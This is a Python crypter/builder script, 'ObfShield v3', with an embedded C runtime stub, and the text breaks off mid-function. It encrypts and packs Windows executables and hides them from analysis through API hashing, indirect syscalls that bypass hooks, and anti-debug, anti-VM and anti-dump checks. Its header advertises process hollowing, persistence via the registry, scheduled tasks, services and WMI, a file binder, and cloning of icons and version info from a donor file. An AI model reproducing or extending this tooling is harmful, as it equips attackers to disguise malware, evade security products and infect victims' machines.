#!/usr/bin/env python3
# obfshield.py - ObfShield v3: full PE protector / evasion builder
# Input EXE/DLL -> protected EXE / DLL / PIC shellcode with:
#   ChaCha20 + LZSS, per-build polymorphism, API hashing (no IAT), indirect syscalls,
#   anti-debug, anti-VM, anti-analysis, anti-dump++, process hollowing, persistence
#   (Run / schtasks / Startup / service / WMI), mutex, binder, icon/version cloning,
#   DLL mode, shellcode mode, profiles.
# Builder: Python 3 + mingw-w64. Target: Windows x86/x64.

import argparse
import hashlib
import json
import os
import re
import secrets
import shutil
import struct
import subprocess
import sys
import tempfile
from pathlib import Path

# =============================================================
# Crypto: ChaCha20 (RFC 8439)
# =============================================================

def _rotl32(v, c):
    v &= 0xFFFFFFFF
    return ((v << c) & 0xFFFFFFFF) | (v >> (32 - c))

def _quarter_round(s, a, b, c, d):
    s[a] = (s[a] + s[b]) & 0xFFFFFFFF; s[d] ^= s[a]; s[d] = _rotl32(s[d], 16)
    s[c] = (s[c] + s[d]) & 0xFFFFFFFF; s[b] ^= s[c]; s[b] = _rotl32(s[b], 12)
    s[a] = (s[a] + s[b]) & 0xFFFFFFFF; s[d] ^= s[a]; s[d] = _rotl32(s[d], 8)
    s[c] = (s[c] + s[d]) & 0xFFFFFFFF; s[b] ^= s[c]; s[b] = _rotl32(s[b], 7)

def chacha20_block(key32, counter, nonce12):
    st = [0x61707865, 0x3320646e, 0x79622d32, 0x6b206574]
    st += list(struct.unpack('<8I', key32))
    st += [counter & 0xFFFFFFFF]
    st += list(struct.unpack('<3I', nonce12))
    w = st[:]
    for _ in range(10):
        _quarter_round(w, 0,4,8,12); _quarter_round(w, 1,5,9,13)
        _quarter_round(w, 2,6,10,14); _quarter_round(w, 3,7,11,15)
        _quarter_round(w, 0,5,10,15); _quarter_round(w, 1,6,11,12)
        _quarter_round(w, 2,7,8,13); _quarter_round(w, 3,4,9,14)
    return struct.pack('<16I', *[(w[i] + st[i]) & 0xFFFFFFFF for i in range(16)])

def chacha20_xor(data, key32, nonce12, counter=1):
    out = bytearray(len(data))
    for i in range(0, len(data), 64):
        ks = chacha20_block(key32, counter + (i // 64), nonce12)
        chunk = data[i:i+64]
        for j, b in enumerate(chunk):
            out[i+j] = b ^ ks[j]
    return bytes(out)

# =============================================================
# Compression: LZSS (window 4096, match 3..18)
# =============================================================

def lzss_compress(data):
    out = bytearray()
    i, n = 0, len(data)
    WINDOW, MIN_MATCH, MAX_MATCH = 4096, 3, 18
    while i < n:
        flag_pos = len(out)
        out.append(0)
        flags = 0
        for bit in range(8):
            if i >= n:
                continue
            best_len, best_off = 0, 0
            maxl = min(MAX_MATCH, n - i)
            if maxl >= MIN_MATCH:
                first = data[i]
                pos = max(0, i - WINDOW)
                while pos < i:
                    if data[pos] == first:
                        m = 1
                        while m < maxl and data[pos+m] == data[i+m]:
                            m += 1
                        if m > best_len:
                            best_len, best_off = m, i - pos
                            if best_len == maxl:
                                break
                    pos += 1
            if best_len >= MIN_MATCH:
                off = best_off - 1
                ln = best_len - MIN_MATCH
                out.append((off >> 4) & 0xFF)
                out.append(((off & 0x0F) << 4) | (ln & 0x0F))
                i += best_len
            else:
                out.append(data[i])
                flags |= 1 << bit
                i += 1
        out[flag_pos] = flags
    return bytes(out)

def lzss_decompress_check(inp, out_len):
    out = bytearray()
    ip = 0
    while ip < len(inp) and len(out) < out_len:
        flags = inp[ip]; ip += 1
        for bit in range(8):
            if len(out) >= out_len:
                break
            if flags & (1 << bit):
                if ip >= len(inp):
                    return None
                out.append(inp[ip]); ip += 1
            else:
                if ip + 1 > len(inp):
                    return None
                b1, b2 = inp[ip], inp[ip+1]; ip += 2
                off = (((b1 << 4) | (b2 >> 4)) & 0xFFF) + 1
                ln = (b2 & 0x0F) + 3
                if off > len(out):
                    return None
                for _ in range(ln):
                    if len(out) >= out_len:
                        break
                    out.append(out[len(out) - off])
    return bytes(out) if len(out) == out_len else None

# =============================================================
# Hashing & PE helpers
# =============================================================

def ror13(s):
    h = 0xFFFFFFFF
    for c in s.upper().encode():
        h = _rotl32(h, 13) ^ c
    return h & 0xFFFFFFFF

def fnv1a(s):
    h = 0x811C9DC5
    for c in s.encode():
        h = ((h ^ c) * 0x01000193) & 0xFFFFFFFF
    return h

def pe_info(data):
    if len(data) < 0x40 or data[:2] != b'MZ':
        raise ValueError('not a PE (MZ missing)')
    e_lfanew = struct.unpack_from('<I', data, 0x3C)[0]
    if e_lfanew + 24 > len(data) or data[e_lfanew:e_lfanew+4] != b'PE\0\0':
        raise ValueError('not a PE (PE signature missing)')
    machine, nsec, _, _, _, opt_size, chars = struct.unpack_from('<HHIIIHH', data, e_lfanew + 4)
    opt_off = e_lfanew + 24
    magic = struct.unpack_from('<H', data, opt_off)[0]
    if magic == 0x20B:
        arch = 'x64'
        entry = struct.unpack_from('<I', data, opt_off + 16)[0]
        image_base = struct.unpack_from('<Q', data, opt_off + 24)[0]
        dd_off = opt_off + 112
    elif magic == 0x10B:
        arch = 'x86'
        entry = struct.unpack_from('<I', data, opt_off + 16)[0]
        image_base = struct.unpack_from('<I', data, opt_off + 28)[0]
        dd_off = opt_off + 96
    else:
        raise ValueError(f'unknown optional header magic 0x{magic:x}')
    if machine not in (0x8664, 0x14C):
        raise ValueError(f'unsupported machine 0x{machine:x}')
    return {'arch': arch, 'machine': machine, 'entry': entry, 'image_base': image_base,
            'nsec': nsec, 'opt_size': opt_size, 'chars': chars, 'dd_off': dd_off,
            'pe_off': e_lfanew, 'data_dirs': [struct.unpack_from('<II', data, dd_off + i*8) for i in range(16)],
            'sec_off': opt_off + opt_size}

def c_array(data, per_line=16):
    return '\n'.join('    ' + ','.join(f'0x{b:02X}' for b in data[i:i+per_line]) + ','
                     for i in range(0, len(data), per_line))

def obf_string(s, key=None):
    """Return (C initializer array, len, key) for runtime-XOR string."""
    key = key if key is not None else secrets.randbelow(251) + 1
    enc = bytes(((c ^ ((key + i * 7) & 0xFF)) & 0xFF) for i, c in enumerate(s.encode()))
    return ','.join(f'0x{b:02X}' for b in enc), len(enc), key

# =============================================================
# Resource / icon / version extraction from donor PE
# =============================================================

def _rva_to_off(data, info, rva):
    for i in range(info['nsec']):
        so = info['sec_off'] + i * 40
        vsz, va, rsz, roff = struct.unpack_from('<IIII', data, so + 8)
        if va <= rva < va + max(vsz, rsz):
            return roff + (rva - va)
    return None

def _walk_rsrc(data, info, base_off, dir_off, path, out):
    _, _, _, _, n_named, n_id = struct.unpack_from('<IIHHHH', data, base_off + dir_off)
    entries_off = base_off + dir_off + 16
    for i in range(n_named + n_id):
        name_or_id = struct.unpack_from('<I', data, entries_off + i * 8)[0]
        off_to_data = struct.unpack_from('<I', data, entries_off + i * 8 + 4)[0]
        key = name_or_id & 0x7FFFFFFF
        if off_to_data & 0x80000000:
            _walk_rsrc(data, info, base_off, off_to_data & 0x7FFFFFFF, path + [key], out)
        else:
            de = base_off + off_to_data
            drva, dsz, cp, reserved = struct.unpack_from('<IIII', data, de)
            foff = _rva_to_off(data, info, drva)
            if foff is not None and foff + dsz <= len(data):
                out.append((path + [key], data[foff:foff+dsz]))

def extract_donor_resources(donor):
    """Extract first icon group (as .ico bytes) and VS_VERSION_INFO fields."""
    data = Path(donor).read_bytes()
    info = pe_info(data)
    rsrc_rva, rsrc_sz = info['data_dirs'][2]
    if not rsrc_rva:
        return None, {}
    base_off = _rva_to_off(data, info, rsrc_rva)
    if base_off is None:
        return None, {}
    entries = []
    _walk_rsrc(data, info, base_off, 0, [], entries)
    ico = None
    groups = [(p, b) for p, b in entries if len(p) >= 3 and p[0] == 14]
    icons = {p[2]: b for p, b in entries if len(p) >= 3 and p[0] == 3}
    if groups:
        _, gb = groups[0]
        # GRPICONDIR (6) + GRPICONDIRENTRY (14*n, last field is WORD nID)
        count = struct.unpack_from('<H', gb, 4)[0]
        if 6 + 14 * count <= len(gb):
            hdr = bytearray(gb[:6])   # convert to .ico ICONDIR (6) + ICONDIRENTRY (16*n)
            blobs = bytearray()
            ok = True
            for i in range(count):
                w, h, cc, r, planes, bpp, size, nid = struct.unpack_from('<BBBBHHIH', gb, 6 + i * 14)
                icon = icons.get(nid)
                if icon is None:
                    icon = next((v for v in icons.values() if len(v) == size), None)
                if icon is None:
                    ok = False; break
                hdr += struct.pack('<BBBBHHII', w, h, cc, r, planes, bpp, len(icon),
                                   6 + 16 * count + len(blobs))
                blobs += icon
            if ok and blobs:
                ico = bytes(hdr + blobs)
    # version strings (UTF-16LE "Key\0Value\0" pairs in VS_VERSION_INFO)
    meta = {}
    for p, b in entries:
        if p and p[0] == 16:
            try:
                text = b.decode('utf-16-le', errors='ignore')
                for m in re.finditer(r'(CompanyName|FileDescription|FileVersion|InternalName|LegalCopyright|OriginalFilename|ProductName|ProductVersion)\x00+([^\x00]+)\x00', text):
                    meta[m.group(1)] = m.group(2)
            except Exception:
                pass
    return ico, meta

# =============================================================
# Stub template (embedded from stub_v3.c at build time)
# =============================================================
STUB_TEMPLATE = r'''
/* ObfShield v3 runtime stub - compiled per-build by obfshield.py
 * No CRT, no static imports: all Win32/NT APIs resolved by ROR13 hash via PEB LDR.
 */
#define _WIN32_WINNT 0x0601
#include <stdint.h>
#include <stddef.h>
#define MAX_PATH 260
#if OS64
#define WINAPI
#define NTAPI
#else
#define WINAPI __attribute__((stdcall))
#define NTAPI __attribute__((stdcall))
#endif

#if defined(__x86_64__) || defined(_M_X64)
#define OS64 1
typedef uint64_t uptr;
#else
#define OS64 0
typedef uint32_t uptr;
#endif

/* ---- feature flags (patched per build) ---- */
#define CFG_ANTI_DEBUG     __CFG_ANTI_DEBUG__
#define CFG_ANTI_VM        __CFG_ANTI_VM__
#define CFG_ANTI_ANALYSIS  __CFG_ANTI_ANALYSIS__
#define CFG_ANTI_DUMP      __CFG_ANTI_DUMP__
#define CFG_DELAY          __CFG_DELAY__
#define CFG_INDIRECT_SYSCALL __CFG_INDIRECT_SYSCALL__
#define CFG_API_HASHING    __CFG_API_HASHING__
#define CFG_BLOCK_DLL      __CFG_BLOCK_DLL__
#define CFG_VEH_VAULT      __CFG_VEH_VAULT__
#define CFG_PERSISTENCE    __CFG_PERSISTENCE__
#define CFG_MELT           __CFG_MELT__
#define CFG_MUTEX          __CFG_MUTEX__
#define CFG_BINDER         __CFG_BINDER__
#define CFG_ENCRYPTION     __CFG_ENCRYPTION__
#define CFG_COMPRESSION    __CFG_COMPRESSION__
#define CFG_OEP_RVA        __CFG_OEP_RVA__
#define CFG_IMAGE_SIZE     __CFG_IMAGE_SIZE__
#define CFG_IMAGE_BASE     __CFG_IMAGE_BASE__
#define CFG_HOST_MODE      __CFG_HOST_MODE__      /* 0=inprocess, 1=hollowing, 2=dll, 3=shellcode */
#define CFG_SYS_COUNT      __CFG_SYS_COUNT__

/* ---- embedded config ---- */
#define CFGSEC
static const unsigned char g_payload[] CFGSEC = { __PAYLOAD_BYTES__ };
static const unsigned int  g_payload_len CFGSEC = __PAYLOAD_LEN__;
static const unsigned int  g_payload_raw_len = __PAYLOAD_RAW_LEN__;
static const unsigned char g_key[32] CFGSEC = { __KEY_BYTES__ };
static const unsigned char g_nonce[12] CFGSEC = { __NONCE_BYTES__ };

/* obfuscated strings: __STR_*__ expanded by builder into {enc}, len, key */
typedef struct { const unsigned char* enc; uint32_t len; unsigned char key; } OSTr;
#define OSTr(name) (OSTr){ g_s_##name##_enc, sizeof(g_s_##name##_enc), g_s_##name##_key }
static const unsigned char g_s_host_enc[] CFGSEC = { __STR_HOST__ };
static const unsigned char g_s_host_key CFGSEC = __KEY_HOST__;
static const unsigned char g_s_drop_enc[] CFGSEC = { __STR_DROP__ };
static const unsigned char g_s_drop_key CFGSEC = __KEY_DROP__;
static const unsigned char g_s_runval_enc[] CFGSEC = { __STR_RUNVAL__ };
static const unsigned char g_s_runval_key CFGSEC = __KEY_RUNVAL__;
static const unsigned char g_s_task_enc[] CFGSEC = { __STR_TASK__ };
static const unsigned char g_s_task_key CFGSEC = __KEY_TASK__;
static const unsigned char g_s_mutex_enc[] CFGSEC = { __STR_MUTEX__ };
static const unsigned char g_s_mutex_key CFGSEC = __KEY_MUTEX__;
static const unsigned char g_s_bind_enc[] CFGSEC = { __STR_BIND__ };
static const unsigned char g_s_bind_key CFGSEC = __KEY_BIND__;
static const unsigned char g_s_bindname_enc[] CFGSEC = { __STR_BINDNAME__ };
static const unsigned char g_s_bindname_key CFGSEC = __KEY_BINDNAME__;
static const unsigned char g_s_wmi_enc[] CFGSEC = { __STR_WMI__ };
static const unsigned char g_s_wmi_key CFGSEC = __KEY_WMI__;
static const unsigned char g_persist_mask CFGSEC = __PERSIST_MASK__;
static const unsigned char g_custom_mask CFGSEC  = __CUSTOM_MASK__;  /* bit0: custom drop path */

#if CFG_BINDER
typedef struct { const char* name; uint32_t name_len; uint32_t size; uint32_t exec; const unsigned char* data; } BoundFile;
__BIND_TABLE__
#endif

/* ---- ROR13 API hash table (filled by ResolveAPIs) ---- */
enum {
    __API_ENUM__,
    API_COUNT
};
static void* g_api[API_COUNT] CFGSEC;
static const uint32_t g_api_hash[API_COUNT] CFGSEC = { __API_HASHES__ };
static const uint32_t g_api_mod[API_COUNT] CFGSEC  = { __API_MODS__ };

/* ---- polymorphic junk ---- */
__POLY_JUNK__

/* ---- minimal primitives (no CRT) ---- */
/* compiler-emitted libc symbol replacements (keeps PE import table empty) */
void* memcpy(void* d, const void* s, size_t n){
    unsigned char* a=(unsigned char*)d; const unsigned char* b=(const unsigned char*)s;
    for(size_t i=0;i<n;i++) a[i]=b[i]; return d;
}
void* memset(void* d, int c, size_t n){
    unsigned char* a=(unsigned char*)d; for(size_t i=0;i<n;i++) a[i]=(unsigned char)c; return d;
}
size_t strlen(const char* s){ size_t n=0; while(s[n]) n++; return n; }
void ___chkstk_ms(void){}
void __chkstk(void){}

static void xmemcpy(void* dst, const void* src, size_t n){
    unsigned char* d=(unsigned char*)dst; const unsigned char* s=(const unsigned char*)src;
    for(size_t i=0;i<n;i++) d[i]=s[i];
}
static void xmemset(void* d, int v, size_t n){
    unsigned char* p=(unsigned char*)d; for(size_t i=0;i<n;i++) p[i]=(unsigned char)v;
}
static size_t xstrlen(const char* s){ size_t n=0; while(s[n]) n++; return n; }
static int xstrcmpi(const char* a, const char* b){
    while(*a && *b){
        char ca=*a, cb=*b;
        if(ca>='A'&&ca<='Z') ca+=32;
        if(cb>='A'&&cb<='Z') cb+=32;
        if(ca!=cb) return (unsigned char)ca-(unsigned char)cb;
        a++; b++;
    }
    return (unsigned char)*a-(unsigned char)*b;
}
static int xstrncmp(const char* a, const char* b, size_t n){
    for(size_t i=0;i<n;i++){
        if(a[i]!=b[i]) return (unsigned char)a[i]-(unsigned char)b[i];
        if(!a[i]) return 0;
    }
    return 0;
}
static void deobf(OSTr s, char* out){
    for(uint32_t i=0;i<s.len;i++) out[i]=(char)(s.enc[i] ^ ((unsigned char)((s.key + i*7) & 0xFF)));
    out[s.len]=0;
}
static uint32_t rotl32(uint32_t v, int c){ return (v<<c)|(v>>(32-c)); }
static uint32_t ror13_u8(uint32_t h, unsigned char c){
    if(c>='a'&&c<='z') c=(unsigned char)(c-32);
    return rotl32(h,13) ^ c;
}
static uint32_t hash_ascii(const char* s){
    uint32_t h=0xFFFFFFFF;
    for(; *s; s++) h=ror13_u8(h,(unsigned char)*s);
    return h;
}
static uint32_t hash_utf16_upper(const uint16_t* s, uint16_t maxlen){
    uint32_t h=0xFFFFFFFF;
    for(uint16_t i=0;i<maxlen && s[i];i++){
        unsigned char c=(unsigned char)(s[i]&0xFF);
        h=ror13_u8(h,c);
    }
    return h;
}

/* ---- PEB / LDR ---- */
typedef struct _LIST_ENTRY { struct _LIST_ENTRY *Flink, *Blink; } LIST_ENTRY;
typedef struct {
    uint16_t Length, MaximumLength;
    uint16_t* Buffer;
} UNICODE_STR;
typedef struct {
    LIST_ENTRY InLoadOrderModuleList;
    LIST_ENTRY InMemoryOrderModuleList;
    LIST_ENTRY InInitializationOrderModuleList;
    void* DllBase;
    void* EntryPoint;
    uint32_t SizeOfImage;
    UNICODE_STR FullDllName;
    UNICODE_STR BaseDllName;
    uint32_t Flags;
    uint16_t LoadCount;
    uint16_t TlsTableIndex;
} LDR_DATA_TABLE_ENTRY;
typedef struct {
    uint32_t Length;
    uint8_t Initialized;
    void* SsHandle;
    LIST_ENTRY InLoadOrderModuleList;
} PEB_LDR_DATA;
typedef struct {
    uint8_t InheritedAddressSpace, ReadImageFileExecOptions, BeingDebugged, Spare;
    void* Mutant;
    void* ImageBaseAddress;
    PEB_LDR_DATA* Ldr;
    /* rest omitted */
} PEB_T;

#if OS64
static inline PEB_T* get_peb(void){
    PEB_T* p; __asm__ __volatile__("movq %%gs:0x60, %0" : "=r"(p)); return p;
}
#else
static inline PEB_T* get_peb(void){
    PEB_T* p; __asm__ __volatile__("movl %%fs:0x30, %0" : "=r"(p)); return p;
}
#endif

static LDR_DATA_TABLE_ENTRY* find_module(uint32_t mod_hash){
    PEB_T* peb=get_peb();
    if(!peb || !peb->Ldr) return NULL;
    LIST_ENTRY* head=&peb->Ldr->InLoadOrderModuleList;
    for(LIST_ENTRY* e=head->Flink; e!=head; e=e->Flink){
        LDR_DATA_TABLE_ENTRY* m=(LDR_DATA_TABLE_ENTRY*)((unsigned char*)e - offsetof(LDR_DATA_TABLE_ENTRY, InLoadOrderModuleList));
        if(m->BaseDllName.Buffer && hash_utf16_upper(m->BaseDllName.Buffer, m->BaseDllName.Length/2)==mod_hash)
            return m;
    }
    return NULL;
}

static void* get_export(void* base, uint32_t fn_hash){
    if(!base) return NULL;
    unsigned char* b=(unsigned char*)base;
    uint32_t peoff=*(uint32_t*)(b+0x3C);
    if(*(uint16_t*)(b+peoff)!=0x4550) return NULL;
    uint16_t magic=*(uint16_t*)(b+peoff+24);
    uint32_t dd = (magic==0x20B) ? (peoff+24+112) : (peoff+24+96);
    uint32_t exp_rva=*(uint32_t*)(b+dd);
    if(!exp_rva) return NULL;
    unsigned char* exp=b+exp_rva;
    uint32_t nfuncs=*(uint32_t*)(exp+20), nnames=*(uint32_t*)(exp+24);
    uint32_t addr_funcs=*(uint32_t*)(exp+28), addr_names=*(uint32_t*)(exp+32), addr_ords=*(uint32_t*)(exp+36);
    uint32_t* names=(uint32_t*)(b+addr_names);
    uint16_t* ords=(uint16_t*)(b+addr_ords);
    uint32_t* funcs=(uint32_t*)(b+addr_funcs);
    for(uint32_t i=0;i<nnames;i++){
        const char* nm=(const char*)(b+names[i]);
        if(hash_ascii(nm)==fn_hash){
            uint16_t ord=ords[i];
            return b+funcs[ord];
        }
    }
    return NULL;
}

static void resolve_apis(void){
    for(int i=0;i<API_COUNT;i++){
        LDR_DATA_TABLE_ENTRY* m=find_module(g_api_mod[i]);
        g_api[i]=m ? get_export(m->DllBase, g_api_hash[i]) : NULL;
    }
}

/* generic Win32 typedefs */
typedef void* HANDLE;
typedef uint32_t DWORD;
typedef int BOOL;
typedef void* FARPROC;
typedef DWORD (WINAPI *pGetLastError)(void);
typedef DWORD (WINAPI *pGetCurrentProcessId)(void);
typedef HANDLE (WINAPI *pLoadLibraryA)(const char*);
typedef FARPROC (WINAPI *pGetProcAddress)(HANDLE, const char*);
typedef void (WINAPI *pExitProcess)(uint32_t);
typedef HANDLE (WINAPI *pCreateMutexA)(void*, BOOL, const char*);
typedef BOOL (WINAPI *pCreateProcessA)(const char*, char*, void*, void*, BOOL, DWORD, void*, const char*, void*, void*);
typedef HANDLE (WINAPI *pCreateFileA)(const char*, DWORD, DWORD, void*, DWORD, DWORD, HANDLE);
typedef BOOL (WINAPI *pWriteFile)(HANDLE, const void*, DWORD, DWORD*, void*);
typedef BOOL (WINAPI *pCloseHandle)(HANDLE);
typedef BOOL (WINAPI *pCopyFileA)(const char*, const char*, BOOL);
typedef BOOL (WINAPI *pDeleteFileA)(const char*);
typedef BOOL (WINAPI *pSetFileAttributesA)(const char*, DWORD);
typedef DWORD (WINAPI *pGetModuleFileNameA)(HANDLE, char*, DWORD);
typedef DWORD (WINAPI *pGetEnvironmentVariableA)(const char*, char*, DWORD);
typedef BOOL (WINAPI *pCreateDirectoryA)(const char*, void*);
typedef void (WINAPI *pSleep)(DWORD);
typedef DWORD (WINAPI *pGetTickCount)(void);
typedef BOOL (WINAPI *pQueryPerformanceFrequency)(int64_t*);
typedef BOOL (WINAPI *pQueryPerformanceCounter)(int64_t*);
typedef BOOL (WINAPI *pIsDebuggerPresent)(void);
typedef BOOL (WINAPI *pCheckRemoteDebuggerPresent)(HANDLE, BOOL*);
typedef HANDLE (WINAPI *pCreateToolhelp32Snapshot)(DWORD, DWORD);
typedef BOOL (WINAPI *pProcess32First)(HANDLE, void*);
typedef BOOL (WINAPI *pProcess32Next)(HANDLE, void*);
typedef BOOL (WINAPI *pModule32First)(HANDLE, void*);
typedef BOOL (WINAPI *pModule32Next)(HANDLE, void*);
typedef DWORD (WINAPI *pRegOpenKeyExA)(HANDLE, const char*, DWORD, DWORD, HANDLE*);
typedef DWORD (WINAPI *pRegSetValueExA)(HANDLE, const char*, DWORD, DWORD, const unsigned char*, DWORD);
typedef DWORD (WINAPI *pRegQueryValueExA)(HANDLE, const char*, DWORD, DWORD*, unsigned char*, DWORD*);
typedef DWORD (WINAPI *pRegCloseKey)(HANDLE);
typedef int (WINAPI *pGetSystemMetrics)(int);
typedef BOOL (WINAPI *pGlobalMemoryStatusEx)(void*);
typedef void (WINAPI *pGetSystemInfo)(void*);
typedef BOOL (WINAPI *pGetDiskFreeSpaceExA)(const char*, int64_t*, int64_t*, void*);
typedef DWORD (WINAPI *pGetComputerNameA)(char*, DWORD*);
typedef BOOL (WINAPI *pGetCursorPos)(void*);
typedef void* (WINAPI *pVirtualAlloc)(void*, size_t, DWORD, DWORD);
typedef BOOL (WINAPI *pVirtualFree)(void*, size_t, DWORD);
typedef BOOL (WINAPI *pVirtualProtect)(void*, size_t, DWORD, DWORD*);
typedef void (WINAPI *pFlushInstructionCache)(HANDLE, void*, size_t);
typedef HANDLE (WINAPI *pAddVectoredExceptionHandler)(DWORD, void*);
typedef BOOL (WINAPI *pSetProcessMitigationPolicy)(int, void*, size_t);
typedef BOOL (WINAPI *pGetAdaptersInfo)(void*, uint32_t*);

#define A(name) ((p##name)g_api[API_##name])

/* ---- indirect syscalls (x64) + SSN discovery ---- */
typedef struct { uint32_t ssn; void* gadget; } SysEntry;
static SysEntry g_sys[CFG_SYS_COUNT] CFGSEC;

/* SSN derivation by sorted Zw* export RVA order; gadget is 0F 05 C3 inside ntdll */
static const uint32_t g_sys_hash[CFG_SYS_COUNT] CFGSEC = { __SYS_HASHES__ };

static uint32_t find_export_rva(void* base, uint32_t fn_hash){
    if(!base) return 0;
    unsigned char* b=(unsigned char*)base;
    uint32_t peoff=*(uint32_t*)(b+0x3C);
    uint16_t magic=*(uint16_t*)(b+peoff+24);
    uint32_t dd=(magic==0x20B)?(peoff+24+112):(peoff+24+96);
    uint32_t exp_rva=*(uint32_t*)(b+dd);
    if(!exp_rva) return 0;
    unsigned char* exp=b+exp_rva;
    uint32_t nnames=*(uint32_t*)(exp+24);
    uint32_t* names=(uint32_t*)(b+*(uint32_t*)(exp+32));
    uint16_t* ords=(uint16_t*)(b+*(uint32_t*)(exp+36));
    uint32_t* funcs=(uint32_t*)(b+*(uint32_t*)(exp+28));
    for(uint32_t i=0;i<nnames;i++){
        if(hash_ascii((const char*)(b+names[i]))==fn_hash) return funcs[ords[i]];
    }
    return 0;
}

static void* find_syscall_gadget(unsigned char* b, size_t sz){
    size_t limit = (sz > 0x200000) ? 0x200000 : sz; /* first 2MB of ntdll is enough */
    for(size_t i=0;i+3<limit;i++){
        if(b[i]==0x0F && b[i+1]==0x05 && b[i+2]==0xC3) return (void*)(b+i);
    }
    return NULL;
}

static void init_syscalls(void){
#if CFG_INDIRECT_SYSCALL && OS64
    LDR_DATA_TABLE_ENTRY* ntdll=find_module(__MOD_HASH_NTDLL__u); /* NTDLL.DLL */
    if(!ntdll) return;
    unsigned char* b=(unsigned char*)ntdll->DllBase;
    size_t imgsz=ntdll->SizeOfImage;
    void* gadget=find_syscall_gadget(b, imgsz);
    if(!gadget) return;
    /* count Zw* exports in RAM for SSN derivation (handles ntdll hooks) */
    uint32_t peoff=*(uint32_t*)(b+0x3C);
    uint32_t dd=peoff+24+112;
    uint32_t exp_rva=*(uint32_t*)(b+dd);
    if(!exp_rva) return;
    unsigned char* exp=b+exp_rva;
    uint32_t nnames=*(uint32_t*)(exp+24);
    uint32_t* names=(uint32_t*)(b+*(uint32_t*)(exp+32));
    uint16_t* ords=(uint16_t*)(b+*(uint32_t*)(exp+36));
    uint32_t* funcs=(uint32_t*)(b+*(uint32_t*)(exp+28));
    for(int k=0;k<CFG_SYS_COUNT;k++){
        uint32_t trva=find_export_rva(ntdll->DllBase, g_sys_hash[k]);
        if(!trva) continue;
        uint32_t ssn=0;
        for(uint32_t i=0;i<nnames;i++){
            const char* nm=(const char*)(b+names[i]);
            if(nm[0]=='Z' && nm[1]=='w' && funcs[ords[i]] < trva) ssn++;
        }
        g_sys[k].ssn=ssn;
        g_sys[k].gadget=gadget;
    }
#endif
}

#if OS64
/* x64 Windows syscall ABI: r10=a1, rdx=a2, r8=a3, r9=a4, [rsp+40]=a5, [rsp+48]=a6
 * Stack layout before `jmp gadget`:
 *   [rsp+0..32]=5 shadow qwords, [rsp+40]=a5, [rsp+48]=a6, [rsp+56]=caller return addr.
 * `syscall; ret` returns directly to our caller with rsp balanced.
 */
static int NtCall(int idx, uptr a1, uptr a2, uptr a3, uptr a4, uptr a5, uptr a6){
#if CFG_INDIRECT_SYSCALL
    if(!g_sys[idx].gadget) return -1;
    register uptr x1 __asm__("r10")  = a1;
    register uptr x2 __asm__("rdx")  = a2;
    register uptr x3 __asm__("r8")   = a3;
    register uptr x4 __asm__("r9")   = a4;
    register uint32_t ss __asm__("r11") = g_sys[idx].ssn;
    register void* gt __asm__("rcx") = g_sys[idx].gadget;
    /* [rsp+40]=a5, [rsp+48]=a6, [rsp+56]=caller return addr; only volatile regs touched */
    __asm__ volatile(
        "sub $56, %%rsp\n\t"
        "mov %[a5], 40(%%rsp)\n\t"
        "mov %[a6], 48(%%rsp)\n\t"
        "mov %[ss], %%eax\n\t"
        "jmp *%[gt]\n\t"
        :
        : "r"(x1), "r"(x2), "r"(x3), "r"(x4), [ss]"r"(ss), [gt]"r"(gt),
          [a5]"r"(a5), [a6]"r"(a6)
        : "memory"
    );
    return -1; /* unreachable: `syscall; ret` returns to NtCall's caller */
#else
    typedef int (NTAPI *pZw)(uptr,uptr,uptr,uptr,uptr,uptr);
    LDR_DATA_TABLE_ENTRY* m=find_module(__MOD_HASH_NTDLL__u);
    if(!m) return -1;
    pZw fn=(pZw)get_export(m->DllBase, g_sys_hash[idx]);
    if(!fn) return -1;
    return fn(a1,a2,a3,a4,a5,a6);
#endif
    return -1;
}
#else
/* x86: call hashed ntdll Zw* directly (indirect syscalls are x64-only) */
static int NtCall(int idx, uptr a1, uptr a2, uptr a3, uptr a4, uptr a5, uptr a6){
    typedef int (NTAPI *pZw)(uptr,uptr,uptr,uptr,uptr,uptr);
    LDR_DATA_TABLE_ENTRY* m=find_module(__MOD_HASH_NTDLL__u);
    if(!m) return -1;
    pZw fn=(pZw)get_export(m->DllBase, g_sys_hash[idx]);
    if(!fn) return -1;
    return fn(a1,a2,a3,a4,a5,a6);
}
#endif

enum { __SYS_ENUM__, SYS_COUNT_ENUM };

/* =============================================================
 * Crypto / decompression
 * ============================================================= */
static void qround(uint32_t* s, int a,int b,int c,int d){
    s[a]+=s[b]; s[d]^=s[a]; s[d]=rotl32(s[d],16);
    s[c]+=s[d]; s[b]^=s[c]; s[b]=rotl32(s[b],12);
    s[a]+=s[b]; s[d]^=s[a]; s[d]=rotl32(s[d],8);
    s[c]+=s[d]; s[b]^=s[c]; s[b]=rotl32(s[b],7);
}
static void chacha20_block(uint32_t out[16], const uint32_t in[16]){
    uint32_t x[16]; for(int i=0;i<16;i++) x[i]=in[i];
    for(int i=0;i<10;i++){
        qround(x,0,4,8,12); qround(x,1,5,9,13); qround(x,2,6,10,14); qround(x,3,7,11,15);
        qround(x,0,5,10,15); qround(x,1,6,11,12); qround(x,2,7,8,13); qround(x,3,4,9,14);
    }
    for(int i=0;i<16;i++) out[i]=x[i]+in[i];
}
/* decrypt slice starting at byte offset `base_off` (64-byte aligned chunks) */
static void chacha20_xor_at(unsigned char* data, size_t len, size_t base_off, uint32_t counter){
    uint32_t st[16];
    st[0]=0x61707865; st[1]=0x3320646e; st[2]=0x79622d32; st[3]=0x6b206574;
    for(int i=0;i<8;i++) st[4+i]=((uint32_t)g_key[i*4]) | ((uint32_t)g_key[i*4+1]<<8) |
        ((uint32_t)g_key[i*4+2]<<16) | ((uint32_t)g_key[i*4+3]<<24);
    st[12]=counter;
    for(int i=0;i<3;i++) st[13+i]=((uint32_t)g_nonce[i*4]) | ((uint32_t)g_nonce[i*4+1]<<8) |
        ((uint32_t)g_nonce[i*4+2]<<16) | ((uint32_t)g_nonce[i*4+3]<<24);
    size_t off=0;
    while(off<len){
        uint32_t blk[16], s[16]; for(int i=0;i<16;i++) s[i]=st[i];
        chacha20_block(blk,s);
        unsigned char ks[64];
        for(int i=0;i<16;i++){
            ks[i*4]=(unsigned char)(blk[i]&0xFF);
            ks[i*4+1]=(unsigned char)((blk[i]>>8)&0xFF);
            ks[i*4+2]=(unsigned char)((blk[i]>>16)&0xFF);
            ks[i*4+3]=(unsigned char)((blk[i]>>24)&0xFF);
        }
        size_t chunk=(len-off>64)?64:(len-off);
        size_t g=base_off+off;
        size_t ki=(g%64);
        for(size_t i=0;i<chunk;i++) data[off+i]^=ks[(ki+i)&63];
